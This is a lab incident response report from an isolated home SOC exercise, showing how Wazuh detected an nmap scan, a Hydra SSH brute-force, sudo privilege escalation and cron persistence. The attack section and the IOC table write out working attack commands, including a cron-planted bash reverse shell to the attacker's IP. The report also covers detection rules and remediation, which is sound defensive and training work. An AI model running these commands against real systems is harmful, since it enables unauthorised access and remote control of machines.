# 🛡️ Incident Response Report — SOC Home Lab

### IR-2025-001 | SSH Brute-Force → Privilege Escalation → Persistence

> \*\*Classification:\*\* Portfolio / Lab Exercise  
> \*\*Analyst:\*\* Vidhz  
> \*\*Date:\*\* June 2025  
> \*\*Environment:\*\* VirtualBox — Kali Linux (Attacker) / Ubuntu 22.04 (Victim) / Wazuh 4.x SIEM  
> \*\*Severity:\*\* 🔴 HIGH | \*\*Status:\*\* ✅ CONTAINED \& REMEDIATED

\---

## Table of Contents

1. [Executive Summary](#1-executive-summary)
2. [Environment Overview](#2-environment-overview)
3. [Attack Chain](#3-attack-chain)
4. [SIEM Detection \& Alerting](#4-siem-detection--alerting-wazuh)
5. [MITRE ATT\&CK Mapping](#5-mitre-attck-mapping)
6. [Indicators of Compromise](#6-indicators-of-compromise-iocs)
7. [Timeline of Events](#7-timeline-of-events)
8. [Incident Response Actions](#8-incident-response-actions)
9. [Root Cause Analysis](#9-root-cause-analysis)
10. [Recommendations](#10-recommendations)
11. [Conclusion](#11-conclusion)

\---

## 1\. Executive Summary

This report documents a full kill-chain attack simulation conducted in an isolated VirtualBox lab to validate detection coverage in a Wazuh SIEM deployment. The exercise simulated a realistic threat actor targeting an Ubuntu Linux server over SSH, progressing through four phases: **network reconnaissance → SSH brute-force → privilege escalation → cron-based persistence**.

All four phases were detected by Wazuh (100% detection rate) using a combination of built-in rules and three custom rules authored for this exercise.

|Metric|Value|
|-|-|
|Attack Phases Simulated|4 (Recon, Brute-Force, PrivEsc, Persistence)|
|Detection Rate|**4 / 4 — 100%**|
|Time to First Alert|\~8 seconds|
|Custom Rules Written|3|
|IOCs Identified|6|
|Overall Severity|**HIGH**|

\---

## 2\. Environment Overview

### Network Topology

|Role|OS|IP Address|Notes|
|-|-|-|-|
|Attacker|Kali Linux 2024.x|192.168.56.101|Nmap, Hydra, netcat|
|Victim|Ubuntu 22.04 LTS|192.168.56.102|OpenSSH 8.9, Wazuh Agent 4.x|
|SIEM Manager|Wazuh 4.x|192.168.56.1 (Host)|ELK Stack backend|

> Network: VirtualBox host-only adapter (192.168.56.0/24) — no internet connectivity during simulation.

\---

## 3\. Attack Chain

### Phase 1 — Reconnaissance

**MITRE ATT\&CK:** `T1595` Active Scanning | `T1046` Network Service Discovery

```bash
nmap -sS -sV -O -p- 192.168.56.0/24 --open
```

**Finding:** Port 22 open on `192.168.56.102`, running OpenSSH 8.9p1. Nmap's SYN burst triggered Wazuh rule `40101`.

\---

### Phase 2 — SSH Brute-Force

**MITRE ATT\&CK:** `T1110.001` Brute Force: Password Guessing

```bash
hydra -l ubuntu -P /usr/share/wordlists/rockyou.txt ssh://192.168.56.102 -t 4
```

**Outcome:** 312 failed attempts in 47 seconds → successful login with `ubuntu:password123`.  
Wazuh fired `5763` (multiple failures) then `5720` (success after brute-force). Custom rule `SSH\_BF\_CUSTOM\_001` triggered at >50 failures in 30s.

\---

### Phase 3 — Privilege Escalation

**MITRE ATT\&CK:** `T1548.003` Abuse Elevation Control: Sudo

```bash
sudo -l           # Reveals NOPASSWD all commands
sudo /bin/bash    # Instant root shell
whoami            # → root
```

**Root Cause:** `ubuntu ALL=(ALL) NOPASSWD:ALL` in sudoers — a critical misconfiguration.  
Wazuh rules `5402` and custom `PRIVESC\_SUDO\_001` fired.

\---

### Phase 4 — Persistence (Cron Backdoor)

**MITRE ATT\&CK:** `T1053.003` Scheduled Task/Job: Cron

```bash
echo '\* \* \* \* \* root bash -i >\& /dev/tcp/192.168.56.101/4444 0>\&1' >> /etc/cron.d/system-update
```

**Effect:** Reverse shell callback every minute to attacker's netcat listener on port 4444.  
Wazuh FIM (`rule 554`) detected new file creation in `/etc/cron.d/`. Custom rule `PERSIST\_CRON\_001` fired CRITICAL.



!\[APT Attack Chain](screenshots/attack\_chain.png)

## 4\. SIEM Detection \& Alerting (Wazuh)

|Phase|Rule ID|Description|Severity|Action|
|-|-|-|-|-|
|Recon|40101|Host scan detected|Medium|Alert + Log|
|SSH Brute-Force|5763|Multiple SSH auth failures|High|Alert + Active Response|
|SSH Brute-Force|5720|SSH success after BF|Critical|Alert + Block IP|
|SSH BF (custom)|`SSH\_BF\_CUSTOM\_001`|>50 failures in 30s|Critical|Alert + Email|
|PrivEsc|5402|Privilege escalation via sudo|High|Alert + Log|
|PrivEsc (custom)|`PRIVESC\_SUDO\_001`|sudo bash/su invocation|Critical|Alert|
|Persistence|554|FIM: File added to cron.d|High|Alert + FIM report|
|Persistence (custom)|`PERSIST\_CRON\_001`|Write to /etc/cron.d detected|Critical|Alert + Email|

### Custom Rule — SSH Brute-Force Threshold

```xml
<rule id="100201" level="15">
  <if\_matched\_sid>5763</if\_matched\_sid>
  <same\_srcip />
  <timeframe>30</timeframe>
  <frequency>50</frequency>
  <description>SSH brute force: >50 failures in 30s from same IP</description>
  <group>authentication\_failures,ssh,brute\_force</group>
</rule>
```

!\[Hydra Brute Force in Progress](screenshots/hydra\_brute\_force.png)

### Custom Rule — Cron Persistence Detection

```xml
<rule id="100301" level="15">
  <if\_sid>554</if\_sid>
  <match>/etc/cron.d/</match>
  <description>PERSISTENCE: New file written to /etc/cron.d/</description>
  <group>persistence,rootkit,cron</group>
</rule>
```

\---

## 5\. MITRE ATT\&CK Mapping

|Phase|Tactic|Technique ID|Technique Name|Detected|
|-|-|-|-|-|
|Recon|Reconnaissance|T1595|Active Scanning|✅|
|Recon|Discovery|T1046|Network Service Discovery|✅|
|Brute-Force|Credential Access|T1110.001|Brute Force: Password Guessing|✅|
|Initial Access|Initial Access|T1078|Valid Accounts (post-BF)|✅|
|PrivEsc|Privilege Escalation|T1548.003|Abuse Elevation: Sudo|✅|
|Persistence|Persistence|T1053.003|Scheduled Task/Job: Cron|✅|
|C2|Command \& Control|T1059.004|Unix Shell Reverse Shell|✅|

> 📌 ATT\&CK Navigator layer JSON is included in `/navigator/` — import at \[mitre-attack.github.io/attack-navigator](https://mitre-attack.github.io/attack-navigator/).

\---

!\[Wazuh Threat Hunting Dashboard](screenshots/wazuh\_dashboard.png)

## 6\. Indicators of Compromise (IOCs)

|Type|Value|Context|Confidence|
|-|-|-|-|
|IPv4 Address|`192.168.56.101`|Attacker machine (Kali)|High|
|Username|`ubuntu`|Compromised account|High|
|Credential|`ubuntu:password123`|Brute-forced SSH credential|High|
|File Path|`/etc/cron.d/system-update`|Malicious persistence cron file|High|
|Cron Payload|`bash -i >\& /dev/tcp/192.168.56.101/4444 0>\&1`|Reverse shell callback|High|
|Port|`4444/TCP`|Netcat listener on attacker|Medium|
|Sudo Config|`ubuntu ALL=(ALL) NOPASSWD:ALL`|Misconfigured sudoers entry|High|

\---

## 7\. Timeline of Events

|Time (T+)|Event|Phase|Wazuh Alert|
|-|-|-|-|
|T+00:00|Nmap SYN scan initiated from `192.168.56.101`|Recon|40101|
|T+00:08|Port 22 confirmed open; OS fingerprint captured|Recon|—|
|T+01:15|Hydra brute-force starts — 4 parallel threads|Brute-Force|5763|
|T+01:20|Wazuh threshold rule fires — >50 failures in 30s|Brute-Force|SSH\_BF\_CUSTOM\_001|
|T+01:58|**Successful SSH login** — `ubuntu:password123`|Initial Access|5720|
|T+02:05|Attacker runs `sudo -l` — discovers NOPASSWD|PrivEsc|—|
|T+02:10|`sudo /bin/bash` executed — root shell obtained|PrivEsc|5402 / PRIVESC\_SUDO\_001|
|T+02:45|`/etc/cron.d/system-update` created|Persistence|554 / PERSIST\_CRON\_001|
|T+03:01|Cron fires — reverse shell connects to `:4444`|C2|Shell activity logged|
|T+03:05|Analyst observes CRITICAL alerts on Wazuh dashboard|Detection|All rules|
|T+03:30|Attacker IP blocked via Wazuh active response|Response|Active Response|
|T+04:00|Cron file removed; sudoers corrected|Remediation|FIM confirms deletion|

\---

## 8\. Incident Response Actions

### Detection \& Triage

Wazuh CRITICAL alerts triggered across all phases. Full attack chain reconstructed end-to-end from SIEM logs (auth.log, auditd, FIM) without external tooling.

### Containment

* Attacker IP blocked via Wazuh active response (iptables DROP rule)
* Compromised SSH session manually terminated
* Reverse shell process killed (`kill -9 <PID>`)

### Eradication

* `/etc/cron.d/system-update` deleted
* NOPASSWD sudo entry removed from `/etc/sudoers`
* `ubuntu` account password reset to strong random credential

### Recovery

* SSH password authentication disabled; key-based auth enforced
* `fail2ban` deployed with aggressive SSH jail (5 attempts / 1hr ban)
* Wazuh FIM policies verified covering `/etc/cron.d/`, `/etc/sudoers`, `/etc/crontab`

### Lessons Learned

Full kill-chain detection validated. Primary gap: misconfigured NOPASSWD sudo enables instant PrivEsc post-compromise — must be treated as critical misconfiguration in any hardening checklist.

\---

## 9\. Root Cause Analysis

|Root Cause|Description|Remediation|
|-|-|-|
|Weak SSH Password|`password123` trivially present in rockyou.txt|Enforce strong policy; disable password auth|
|NOPASSWD Sudo|Full sudo NOPASSWD granted to ubuntu — instant PrivEsc from any account compromise|Remove NOPASSWD; enforce per-command sudo with password|
|No SSH Rate Limiting|No fail2ban or similar — 312 attempts unimpeded|Deploy fail2ban (max 5 attempts, 1hr ban)|

\---

## 10\. Recommendations

|#|Recommendation|Priority|Effort|
|-|-|-|-|
|R-01|Disable SSH password auth; enforce key-based auth only|🔴 Critical|Low|
|R-02|Remove NOPASSWD sudo from all non-service accounts|🔴 Critical|Low|
|R-03|Deploy fail2ban with SSH jail (5 attempts / 1hr ban)|🟠 High|Low|
|R-04|Enable Wazuh active response to auto-block BF IPs|🟠 High|Medium|
|R-05|Extend FIM to `/etc/sudoers`, `/etc/sudoers.d/`, `/etc/crontab`|🟠 High|Low|
|R-06|Add auditd rules for PrivEsc and shell spawning|🟡 Medium|Medium|
|R-07|Write Sigma rules; convert to Wazuh XML for CI/CD testing|🟡 Medium|High|
|R-08|Quarterly purple-team exercises to validate detection coverage|🟢 Low|High|

\---

## 11\. Conclusion

This exercise validated a complete detection pipeline against a realistic four-phase attack chain with **100% detection coverage**. The exercise produced three portfolio artefacts:

* ✅ **Custom Wazuh detection rules** (`/rules/` directory)
* ✅ **This incident response report** (PDF + Markdown)
* ✅ **ATT\&CK Navigator layer** (`/navigator/` directory)

The most valuable analyst outcome: the full attack timeline was reconstructed entirely from SIEM logs — a core skill in real-world SOC and DFIR work.

\---

*IR-2025-001 | Analyst: Vidhz | June 2025 | CONFIDENTIAL — Lab Portfolio*

